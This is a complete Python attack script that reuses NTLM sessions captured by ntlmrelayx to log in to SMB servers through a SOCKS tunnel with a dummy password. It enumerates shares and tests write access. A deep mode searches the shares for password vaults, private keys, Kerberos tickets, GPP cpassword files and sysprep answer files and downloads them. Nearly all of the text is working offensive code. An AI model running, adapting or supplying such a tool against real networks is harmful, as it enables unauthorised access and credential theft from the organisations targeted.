#!/usr/bin/env python3
"""
relay_shares.py - enumerate SMB shares reachable through ntlmrelayx SOCKS relay sessions.

Input (pick one or both):
  * a txt file holding an ntlmrelayx SOCKS session table
    (columns: Protocol  Target  Username  AdminStatus  Port  ID)
  * the live ntlmrelayx HTTP API (--api, default
    http://127.0.0.1:9090/ntlmrelayx/api/v1.0/relays)

Transport: pure impacket over the SOCKS5 tunnel -
  SOCKS5 CONNECT -> NetBIOSTCPSession(sock=tunnel) -> SMB3 (or SMB1) -> SMBConnection.
The type-3 NTLM message carries the exact DOMAIN/USER from the session table, so the
relay plugin binds the request to the captured session. A dummy password is fine:
the relay never verifies credentials.

Examples:
  ./relay_shares.py sessions.txt
  ./relay_shares.py sessions.txt --deep --download
  ./relay_shares.py --api --socks 10.10.14.5:1080 --threads 8
  ./relay_shares.py sessions.txt --dry-run
"""

import argparse
import csv
import json
import os
import re
import socket
import struct
import sys
import threading
import time
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    from impacket.nmb import NetBIOSTCPSession
    from impacket.smbconnection import SMBConnection, SessionError
    from impacket.smb3 import SMB3
    from impacket.nt_errors import (
        STATUS_ACCESS_DENIED, STATUS_LOGON_FAILURE, STATUS_WRONG_PASSWORD,
        STATUS_ACCOUNT_DISABLED, STATUS_ACCOUNT_LOCKED_OUT,
        STATUS_ACCOUNT_RESTRICTION, STATUS_INVALID_WORKSTATION,
        STATUS_PASSWORD_MUST_CHANGE, STATUS_NO_LOGON_SERVERS,
        STATUS_NO_SUCH_USER, STATUS_TRUSTED_DOMAIN_FAILURE,
    )
    import impacket.smb as smb1mod
except ImportError as exc:
    sys.stderr.write("[!] impacket is required (pip install impacket): %s\n" % exc)
    sys.exit(1)

DEFAULT_SOCKS = "127.0.0.1:1080"
DEFAULT_API = "http://127.0.0.1:9090/ntlmrelayx/api/v1.0/relays"
DEFAULT_OUTDIR = "relay_share_results"
# The relay never checks the password; any non-empty value works.
DUMMY_PASSWORD = "relaydummy!"

# --- deep-mode heuristics ------------------------------------------------------
SENSITIVE_KEYWORDS = [
    "password", "passwd", "secret", "credential", "credstore", "token",
    "api_key", "apikey", "privatekey", "private_key", "vault", "laps",
    "autologon", "autoadmin", "unattend", "sysprep", "gpp", "groups.xml",
    "scheduledtask", "datasources", "drivemaps", "services.xml", "printers.xml",
    "kerberos", "keytab", "ccache", "backup", "dump", "hash", "sensitive",
    "confidential", "internal", "admin",
]

SENSITIVE_EXTS = {
    ".kdbx", ".ppk", ".pem", ".key", ".pfx", ".p12", ".p12b", ".ovpn",
    ".rdg", ".rdp", ".vmdk", ".vhdx", ".bak", ".dmp", ".kirbi", ".ccache",
    ".accdb", ".mdb", ".pst", ".ost",
}

# GPP cpassword files (MS-GPP cpassword history) - always flagged in deep mode.
GPP_FILES = {
    "groups.xml", "services.xml", "scheduledtasks.xml", "datasources.xml",
    "drivemaps.xml", "printers.xml",
}

# Share types (srvs.STYPE_*): 0x0 disk tree, 0x1 printer, 0x2 device, IPC$ is special.
STYPE_DISKTREE = 0x00000000
STYPE_PRINTER = 0x00000001


# ---------------------------------------------------------------------------
# Input parsing
# ---------------------------------------------------------------------------
class Session(object):
    """One relayed session: (target, port) + the NTLM identity to replay."""

    def __init__(self, protocol, target, username, admin, port, client_id):
        self.protocol = protocol
        self.target = target
        self.username = username          # DOMAIN/USER or USER (as in the table)
        self.admin = admin                # 'True' / 'False' / 'N/A' ...
        self.port = int(port)
        self.client_id = client_id
        if "/" in username:
            self.domain, self.user = username.split("/", 1)
        elif "\\" in username:
            self.domain, self.user = username.split("\\", 1)
        else:
            self.domain, self.user = "", username

    @property
    def key(self):
        return (self.target, self.port, self.username.upper())

    @property
    def label(self):
        return "%s:%d\\%s" % (self.target, self.port, self.username)

    def __repr__(self):
        return "<Session %s admin=%s id=%s>" % (self.label, self.admin, self.client_id)


def _split_table_row(line):
    """Split one ntlmrelayx table row into >= 6 fields.

    Handles both whitespace-aligned tables and '|' separated exports.
    Returns None for header/separator/short lines.
    """
    line = line.strip()
    if not line or set(line) <= set("-= "):
        return None
    if "|" in line:
        parts = [p.strip() for p in line.split("|")]
    else:
        parts = line.split()
    parts = [p for p in parts if p]
    if len(parts) < 6:
        return None
    protocol, target, username = parts[0], parts[1], parts[2]
    if protocol.lower() not in ("smb", "ldap", "mssql", "http", "ftp", "winrm", "ssh"):
        return None
    # AdminStatus may itself contain spaces ("N/A", "Not admin", ...):
    # Port and ID are always the last two columns.
    admin = " ".join(parts[3:-2])
    port, client_id = parts[-2], parts[-1]
    return protocol, target, username, admin, port, client_id


def parse_sessions_file(path):
    """Parse a socks-table txt (or JSON list-of-lists export) into Sessions."""
    sessions = []
    with open(path, "r", errors="replace") as fh:
        blob = fh.read()

    stripped = blob.lstrip()
    if stripped.startswith("["):
        # JSON export: list of [protocol, target, user, isAdmin, port, clientId]
        try:
            rows = json.loads(blob)
        except ValueError as exc:
            raise SystemExit("[!] %s is not valid JSON: %s" % (path, exc))
        for row in rows:
            if isinstance(row, (list, tuple)) and len(row) >= 6:
                proto, target, user, admin, port, cid = row[:6]
                sessions.append(Session(str(proto), str(target), str(user),
                                        str(admin), port, cid))
        return sessions

    for raw in blob.splitlines():
        parts = _split_table_row(raw)
        if parts is None:
            continue
        proto, target, user, admin, port, cid = parts
        try:
            sessions.append(Session(proto, target, user, admin, port, cid))
        except ValueError:
            sys.stderr.write("[!] skipping row with non-numeric port: %r\n" % raw)
    return sessions


def fetch_api_sessions(api_url, timeout):
    """Pull the live relay table from ntlmrelayx's Flask API."""
    req = urllib.request.Request(api_url, headers={"Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        payload = json.loads(resp.read().decode("utf-8", "replace"))
    if isinstance(payload, dict):
        payload = payload.get("data", payload.get("relays", []))
    sessions = []
    for row in payload:
        if isinstance(row, (list, tuple)) and len(row) >= 6:
            proto, target, user, admin, port, cid = row[:6]
            sessions.append(Session(str(proto), str(target), str(user),
                                    str(admin), port, cid))
    return sessions


def dedupe(sessions):
    """Keep first occurrence of each (target, port, username); SMB only."""
    seen, out = set(), []
    for sess in sessions:
        if sess.protocol.lower() != "smb":
            continue
        if sess.key in seen:
            continue
        seen.add(sess.key)
        out.append(sess)
    return out


# ---------------------------------------------------------------------------
# Minimal SOCKS5 client (greeting + CONNECT only; no auth, no UDP)
# ---------------------------------------------------------------------------
def recv_exact(sock, count):
    """Read exactly `count` bytes or raise socket.timeout / ConnectionError."""
    buf = b""
    while len(buf) < count:
        chunk = sock.recv(count - len(buf))
        if not chunk:
            raise ConnectionError("SOCKS connection closed unexpectedly")
        buf += chunk
    return buf


def socks_connect(socks_host, socks_port, target, port, timeout):
    """Open a SOCKS5 tunnel to target:port through the ntlmrelayx proxy.

    The target string must match what ntlmrelayx registered (it checks
    `targetHost in activeRelays` / `targetPort in activeRelays[target]`),
    so we pass the table's target verbatim: IPv4 literal -> ATYP 0x01,
    anything else -> ATYP 0x03 (domainname).
    """
    sock = socket.create_connection((socks_host, socks_port), timeout=timeout)
    sock.settimeout(timeout)
    try:
        # Greeting: version 5, one method = no authentication (0x00).
        sock.sendall(b"\x05\x01\x00")
        ver, method = recv_exact(sock, 2)
        if ver != 0x05:
            raise ConnectionError("SOCKS proxy returned version 0x%02x" % ver)
        if method != 0x00:
            raise ConnectionError("SOCKS proxy requires auth method 0x%02x" % method)

        # CONNECT request.
        try:
            ip = socket.inet_aton(target)
            request = b"\x05\x01\x00\x01" + ip + struct.pack(">H", port)
        except OSError:
            hostb = target.encode("idna") if not target.isascii() else target.encode()
            request = b"\x05\x01\x00\x03" + bytes([len(hostb)]) + hostb + struct.pack(">H", port)
        sock.sendall(request)

        header = recv_exact(sock, 4)
        if header[0] != 0x05:
            raise ConnectionError("bad SOCKS reply version 0x%02x" % header[0])
        rep = header[1]
        if rep != 0x00:
            reasons = {
                1: "general failure", 2: "connection not allowed",
                3: "network unreachable", 4: "host unreachable",
                5: "connection refused", 6: "TTL expired",
                7: "protocol error", 8: "type not supported",
            }
            raise ConnectionError("SOCKS CONNECT refused: %s (rep=%d) - "
                                  "is target:port an active relay?" % (reasons.get(rep, "unknown"), rep))
        atyp = header[3]
        if atyp == 0x01:
            recv_exact(sock, 4 + 2)
        elif atyp == 0x03:
            n = recv_exact(sock, 1)[0]
            recv_exact(sock, n + 2)
        elif atyp == 0x04:
            recv_exact(sock, 16 + 2)
        else:
            raise ConnectionError("unknown ATYP 0x%02x in SOCKS reply" % atyp)
        return sock
    except Exception:
        sock.close()
        raise


# ---------------------------------------------------------------------------
# SMB transport over the tunnel
# ---------------------------------------------------------------------------
PRINT_LOCK = threading.Lock()

# NTLM statuses that mean "this relayed session is dead for us".
# STATUS_ACCESS_DENIED here usually = the plugin could not match our
# DOMAIN/USER against the captured relay (type-3 mismatch).
DEAD_LOGIN_CODES = {
    STATUS_ACCESS_DENIED,
    STATUS_LOGON_FAILURE,
    STATUS_WRONG_PASSWORD,
    STATUS_ACCOUNT_DISABLED,
    STATUS_ACCOUNT_LOCKED_OUT,
    STATUS_ACCOUNT_RESTRICTION,
    STATUS_INVALID_WORKSTATION,
    STATUS_PASSWORD_MUST_CHANGE,
    STATUS_NO_LOGON_SERVERS,
    STATUS_NO_SUCH_USER,
    STATUS_TRUSTED_DOMAIN_FAILURE,
}


def build_smb_connection(sock, sess, timeout, prefer_smb1=False):
    """Wrap a SOCKS tunnel in NetBIOS framing + SMB and log in as the relayed user.

    Mirrors the plugin's own construction: NetBIOSTCPSession on the tunnel
    socket (NetBIOS session-message framing on 445, no handshake), then
    SMB3/SMB on top. SMB3(target, target, session=...) auto-negotiates;
    login() then drives the type-1/2/3 exchange whose type-3 carries
    DOMAIN/USER so the plugin binds us to the captured session.
    """
    nb = NetBIOSTCPSession("", sess.target, sess.target,
                           sess_port=sess.port, sock=sock)
    if prefer_smb1:
        backend = smb1mod.SMB(sess.target, sess.target,
                              sess_port=sess.port, session=nb)
    else:
        backend = SMB3(sess.target, sess.target, session=nb)
    smb = SMBConnection(existingConnection=backend)
    smb.login(user=sess.user, password=DUMMY_PASSWORD, domain=sess.domain)
    return smb


def enumerate_shares(smb):
    """Return [(name, type, remark), ...] via srvsvc NetShareEnum."""
    raw = smb.listShares()
    shares = []
    for entry in raw:
        try:
            name = entry["shi1_netname"]
            stype = entry["shi1_type"]
            remark = entry["shi1_remark"]
        except (KeyError, IndexError):
            continue
        if isinstance(name, bytes):
            name = name.decode("utf-8", "replace")
        shares.append((name.strip(), int(stype), str(remark or "")))
    return shares


# ---------------------------------------------------------------------------
# Per-session worker
# ---------------------------------------------------------------------------
def connect_and_login(sess, args, socks_host, socks_port):
    """SOCKS5 tunnel -> NetBIOS-framed SMB -> NTLM login as the relayed user.

    Tries SMB2/3 first; on negotiation-level failures (not dead-session NTLM
    statuses) it opens a fresh tunnel and retries over SMB1, unless disabled.
    Returns (smb_connection, sock, dialect_name).
    """
    if args.smb1:
        attempts = [True]
    elif args.no_fallback:
        attempts = [False]
    else:
        attempts = [False, True]

    last_exc = None
    for use_smb1 in attempts:
        sock = None
        try:
            sock = socks_connect(socks_host, socks_port, sess.target,
                                 sess.port, args.timeout)
            sock.settimeout(args.timeout)
            smb = build_smb_connection(sock, sess, args.timeout,
                                       prefer_smb1=use_smb1)
        except SessionError as exc:
            last_exc = exc
            if int(getattr(exc, "error", 0) or 0) in DEAD_LOGIN_CODES:
                if sock is not None:
                    sock.close()
                raise
        except Exception as exc:  # negotiation/parse/timeout -> maybe SMB1 relay
            last_exc = exc
        else:
            return smb, sock, ("SMB1" if use_smb1 else "SMB2/3")
        if sock is not None:
            sock.close()
    raise last_exc if last_exc else RuntimeError("connection failed")


def session_log_path(outdir, sess):
    safe = re.sub(r"[^A-Za-z0-9._@-]", "_",
                  "%s_%d_%s" % (sess.target, sess.port, sess.username))
    return os.path.join(outdir, "logs", safe + ".log")


def write_log(outdir, sess, lines):
    try:
        os.makedirs(os.path.join(outdir, "logs"), exist_ok=True)
        with open(session_log_path(outdir, sess), "w") as fh:
            fh.write("\n".join(lines) + "\n")
    except OSError:
        pass


def process_session(sess, args, socks_host, socks_port, outdir):
    """Run the full pipeline for one relayed session; never raises.

    Console output is buffered per session and flushed as one block when the
    session completes, so concurrent workers never interleave lines.
    """
    result = {
        "sess": sess, "status": "ok", "error": "", "dialect": "",
        "shares": [], "hits": [], "files_seen": 0, "smbmap": "",
    }
    lines = []   # detailed timestamped log -> logs/<session>.log
    view = []    # console block, flushed atomically

    def log(msg):
        lines.append("[%s] %s" % (time.strftime("%H:%M:%S"), msg))

    def emit(msg):
        view.append(msg)

    def finish():
        with PRINT_LOCK:
            for line in view:
                print(line)
        write_log(outdir, sess, lines)

    log("starting (admin=%s client_id=%s)" % (sess.admin, sess.client_id))
    try:
        smb, sock, dialect = connect_and_login(sess, args, socks_host, socks_port)
    except SessionError as exc:
        code = int(getattr(exc, "error", 0) or 0)
        result["status"] = "dead" if code in DEAD_LOGIN_CODES else "error"
        result["error"] = "login failed: 0x%08X %s" % (code, exc)
        log("[dead] %s" % result["error"])
        emit("[-] %-40s %s" % (sess.label, result["error"]))
        emit("")
        finish()
        return result
    except Exception as exc:
        result["status"] = "dead"
        result["error"] = "%s: %s" % (type(exc).__name__, exc)
        log("[dead] %s" % result["error"])
        emit("[-] %-40s %s" % (sess.label, result["error"]))
        emit("")
        finish()
        return result

    result["dialect"] = dialect
    log("authenticated over %s through the SOCKS tunnel" % dialect)

    try:
        shares = enumerate_shares(smb)
    except Exception as exc:
        result["status"] = "error"
        result["error"] = "listShares failed: %s" % exc
        log("[!] %s" % result["error"])
        emit("[+] %-40s %s, but listShares failed: %s" % (sess.label, dialect, exc))
        emit("")
        finish()
        return result

    log("NetShareEnum returned %d share(s)" % len(shares))
    emit("[+] %-40s %s  admin=%s" % (sess.label, dialect, sess.admin))
    if shares:
        emit("        %-24s %-11s %s" % ("Share", "Access", "Comment"))
        emit("        %-24s %-11s %s" % ("-----", "------", "-------"))
    for name, stype, remark in shares:
        if name.upper() == "IPC$":
            kind = "ipc"
        elif stype == STYPE_PRINTER:
            kind = "printer"
        else:
            kind = "disk"
        access = probe_share(smb, name, probe_write=args.probe_write)
        result["shares"].append((name, kind, remark, access))
        log("share %-22s [%-7s] %-7s %s" % (name, kind, access, remark))
        emit("        %-24s %-11s %s" % (name, access, remark))
        if args.deep and kind == "disk" and access != "NO ACCESS":
            log("deep-scanning %s (depth<=%d) ..." % (name, args.max_depth))
            files, hits = harvest_share(smb, name, sess, args, outdir, log)
            result["files_seen"] += files
            for path, reason in hits:
                result["hits"].append((name, path, reason))
                emit("          HIT  \\%s  (%s)" % (path, reason))

    if not shares:
        emit("        (no shares visible)")
    if args.smbmap:
        result["smbmap"] = smbmap_crosscheck(sess, args)
        if result["smbmap"]:
            log("cross-check: %s" % result["smbmap"])
            emit("        %s" % result["smbmap"])

    try:
        smb.logoff()
    except Exception:
        pass
    try:
        sock.close()
    except Exception:
        pass
    log("done: %d share(s), %d file(s) seen, %d hit(s)"
        % (len(result["shares"]), result["files_seen"], len(result["hits"])))
    if result["hits"]:
        emit("        %d sensitive file(s) flagged" % len(result["hits"]))
    emit("")
    finish()
    return result


# ---------------------------------------------------------------------------
# Optional smbmap cross-check (best effort; needs proxychains4)
# ---------------------------------------------------------------------------
def smbmap_crosscheck(sess, args):
    """Run smbmap through proxychains4 as an independent cross-check.

    Returns a short note string; never raises. Skips cleanly when
    proxychains4 or smbmap are not installed.
    """
    import shutil
    import subprocess
    if not shutil.which("proxychains4"):
        return "smbmap cross-check skipped: proxychains4 not installed"
    if not shutil.which("smbmap"):
        return "smbmap cross-check skipped: smbmap not installed"
    cmd = ["proxychains4", "smbmap", "-H", sess.target, "-P", str(sess.port),
           "-u", sess.user, "-p", DUMMY_PASSWORD, "--csv"]
    if sess.domain:
        cmd += ["-d", sess.domain]
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
        out = (proc.stdout or proc.stderr or "").strip().replace("\n", " | ")
        return "smbmap: %s" % out[:400]
    except Exception as exc:
        return "smbmap failed: %s" % exc


# ---------------------------------------------------------------------------
# Reporting
# ---------------------------------------------------------------------------
def write_summary(outdir, results, source):
    os.makedirs(outdir, exist_ok=True)
    summary_path = os.path.join(outdir, "summary.csv")
    dead_lines = []
    with open(summary_path, "w", newline="") as fh:
        writer = csv.writer(fh)
        writer.writerow(["target", "port", "username", "admin", "dialect",
                         "share", "type", "access", "status", "source", "notes"])
        for res in results:
            sess = res["sess"]
            base = [sess.target, sess.port, sess.username, sess.admin,
                    res["dialect"]]
            if res["status"] != "ok":
                dead_lines.append("%s\t%s" % (sess.label, res["error"]))
                writer.writerow(base + ["", "", "", res["status"], source,
                                        res["error"]])
                continue
            if not res["shares"]:
                writer.writerow(base + ["", "", "", "ok", source,
                                        "no shares visible"])
            for name, kind, remark, access in res["shares"]:
                writer.writerow(base + [name, kind, access, "ok", source, remark])
            for share, path, reason in res["hits"]:
                writer.writerow(base + [share, "hit", "", "hit", source,
                                        "%s (%s)" % (path, reason)])
            if res["smbmap"]:
                writer.writerow(base + ["", "", "", "info", source, res["smbmap"]])
    if dead_lines:
        with open(os.path.join(outdir, "dead_sessions.txt"), "w") as fh:
            fh.write("\n".join(dead_lines) + "\n")
    return summary_path


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def build_argparser():
    parser = argparse.ArgumentParser(
        description="Enumerate SMB shares reachable through ntlmrelayx SOCKS "
                    "relay sessions (pure impacket over the tunnel).",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    parser.add_argument("sessions_file", nargs="?",
                        help="txt with the ntlmrelayx SOCKS session table "
                             "(or a JSON list-of-lists export)")
    parser.add_argument("--api", action="store_true",
                        help="also pull sessions from the live ntlmrelayx HTTP API")
    parser.add_argument("--api-url", default=DEFAULT_API,
                        help="ntlmrelayx relay API URL")
    parser.add_argument("--socks", default=DEFAULT_SOCKS,
                        help="ntlmrelayx SOCKS proxy as host:port")
    parser.add_argument("--timeout", type=float, default=20.0,
                        help="per-socket timeout in seconds")
    parser.add_argument("--threads", type=int, default=4,
                        help="number of sessions processed concurrently")
    parser.add_argument("--outdir", default=DEFAULT_OUTDIR,
                        help="output directory for logs/summary/hits")
    parser.add_argument("--deep", action="store_true",
                        help="recursively harvest sensitive files on readable disk shares")
    parser.add_argument("--download", action="store_true",
                        help="with --deep: download flagged files into outdir/hits/")
    parser.add_argument("--probe-write", action="store_true",
                        help="test write access per share (creates and deletes a probe file)")
    parser.add_argument("--max-depth", type=int, default=6,
                        help="deep mode: maximum directory depth")
    parser.add_argument("--max-entries", type=int, default=5000,
                        help="deep mode: maximum entries walked per share")
    parser.add_argument("--smb1", action="store_true",
                        help="force SMB1 transport (skip the SMB2/3 attempt)")
    parser.add_argument("--no-fallback", action="store_true",
                        help="do not retry over SMB1 when SMB2/3 negotiation fails")
    parser.add_argument("--smbmap", action="store_true",
                        help="best-effort smbmap cross-check via proxychains4")
    parser.add_argument("--dry-run", action="store_true",
                        help="parse and print the session list, touch nothing else")
    return parser


def parse_socks_endpoint(value):
    host, sep, port = value.rpartition(":")
    if not sep or not host or not port.isdigit():
        raise SystemExit("[!] --socks must be host:port (got %r)" % value)
    return host, int(port)


def main(argv=None):
    args = build_argparser().parse_args(argv)
    socks_host, socks_port = parse_socks_endpoint(args.socks)

    sessions, source = [], "txt"
    if args.sessions_file:
        try:
            parsed = parse_sessions_file(args.sessions_file)
        except OSError as exc:
            raise SystemExit("[!] cannot read %s: %s" % (args.sessions_file, exc))
        sessions.extend(parsed)
        if args.api:
            source = "txt+api"
    if args.api:
        try:
            api_sessions = fetch_api_sessions(args.api_url, args.timeout)
        except Exception as exc:
            sys.stderr.write("[!] API fetch failed (%s): %s\n" % (args.api_url, exc))
            if not sessions:
                raise SystemExit(1)
        else:
            sessions.extend(api_sessions)
            if not args.sessions_file:
                source = "api"

    sessions = dedupe(sessions)
    if not sessions:
        raise SystemExit("[!] no SMB sessions to work on")

    print("[*] %d unique SMB session(s) via SOCKS %s:%d (source: %s)"
          % (len(sessions), socks_host, socks_port, source))
    if args.dry_run:
        for sess in sessions:
            print("    %-40s admin=%-5s client_id=%s" % (sess.label, sess.admin, sess.client_id))
        print("[*] dry-run: nothing else done")
        return 0

    os.makedirs(args.outdir, exist_ok=True)
    results = []
    with ThreadPoolExecutor(max_workers=max(1, args.threads)) as pool:
        futures = {pool.submit(process_session, sess, args, socks_host,
                               socks_port, args.outdir): sess
                   for sess in sessions}
        for future in as_completed(futures):
            try:
                results.append(future.result())
            except Exception as exc:  # process_session guards internally; be safe
                sess = futures[future]
                sys.stderr.write("[!] worker crashed for %s: %s\n" % (sess.label, exc))

    # Stable ordering: by target then username.
    results.sort(key=lambda r: (r["sess"].target, r["sess"].username))
    summary_path = write_summary(args.outdir, results, source)

    ok = sum(1 for r in results if r["status"] == "ok")
    dead = sum(1 for r in results if r["status"] == "dead")
    shares = sum(len(r["shares"]) for r in results)
    hits = sum(len(r["hits"]) for r in results)
    print("\n[*] %d/%d sessions alive, %d share(s) enumerated, %d sensitive hit(s)"
          % (ok, len(results), shares, hits))
    print("[*] summary  -> %s" % summary_path)
    print("[*] logs     -> %s/logs/" % args.outdir)
    if dead:
        print("[*] dead     -> %s/dead_sessions.txt" % args.outdir)
    if hits and args.download:
        print("[*] hits     -> %s/hits/" % args.outdir)
    return 0


# ---------------------------------------------------------------------------
# Share probing & deep harvest
# ---------------------------------------------------------------------------
def probe_share(smb, name, probe_write=False):
    """Classify access to one share: 'READ', 'READ, WRITE', 'NO ACCESS' or None.

    Never raises: any error is reported as denied.
    """
    try:
        smb.connectTree(name)
    except Exception:
        return "NO ACCESS"
    try:
        smb.listPath(name, "")
    except Exception:
        return "NO ACCESS"
    access = "READ"
    if probe_write:
        probe_name = "\\relayprobe_%d_%s" % (os.getpid(), time.strftime("%H%M%S"))
        try:
            smb.putFile(name, probe_name, lambda data: None)
            access = "READ, WRITE"
            try:
                smb.deleteFile(name, probe_name)
            except Exception:
                pass  # leftover probe file - noted by caller if needed
        except Exception:
            pass
    return access


def classify_hit(fname):
    """Return (is_sensitive, reason) for a filename using keyword/ext/GPP rules."""
    low = fname.lower()
    if low in GPP_FILES:
        return True, "GPP cpassword candidate"
    ext = os.path.splitext(low)[1]
    if ext in SENSITIVE_EXTS:
        return True, "extension %s" % ext
    for kw in SENSITIVE_KEYWORDS:
        if kw in low:
            return True, "keyword '%s'" % kw
    return False, ""


def safe_local(target, username, share, remote_path):
    """Build a filesystem-safe local path under hits/ for a harvested file."""
    def clean(s):
        return re.sub(r"[^A-Za-z0-9._@-]", "_", s)
    return os.path.join(clean(target), clean(username), clean(share),
                        clean(remote_path).lstrip("\\/"))


def harvest_share(smb, name, sess, args, outdir, log):
    """Recursive listing of one share; flags sensitive files, downloads on request.

    Returns (files_seen, hits) where hits is a list of (remote_path, reason).
    """
    files_seen = 0
    hits = []
    queue = [("", 0)]
    while queue:
        path, depth = queue.pop(0)
        try:
            entries = smb.listPath(name, path)
        except Exception as exc:
            log("  [!] listPath %s\\%s failed: %s" % (name, path or "<root>", exc))
            continue
        for ent in entries:
            fname = ent.get_longname() if hasattr(ent, "get_longname") else str(ent["FileName"])
            if fname in (".", ".."):
                continue
            files_seen += 1
            full = (path + "\\" + fname) if path else fname
            is_dir = (ent.is_directory() if hasattr(ent, "is_directory")
                      else bool(int(ent["FileAttributes"]) & 0x10))
            sensitive, reason = classify_hit(fname)
            if sensitive and not is_dir:
                hits.append((full, reason))
                log("  [hit] %s\\%s  (%s)" % (name, full, reason))
                if args.download:
                    local = os.path.join(outdir, "hits",
                                         safe_local(sess.target, sess.username, name, full))
                    try:
                        os.makedirs(os.path.dirname(local), exist_ok=True)
                        with open(local, "wb") as fh:
                            smb.getFile(name, full, fh.write)
                        log("       saved -> %s" % local)
                    except Exception as exc:
                        log("       download failed: %s" % exc)
            if is_dir and depth < args.max_depth:
                queue.append((full, depth + 1))
    if files_seen >= args.max_entries:
        log("  [!] entry cap (%d) reached for %s - listing truncated" % (args.max_entries, name))
    return files_seen, hits


if __name__ == "__main__":
    sys.exit(main())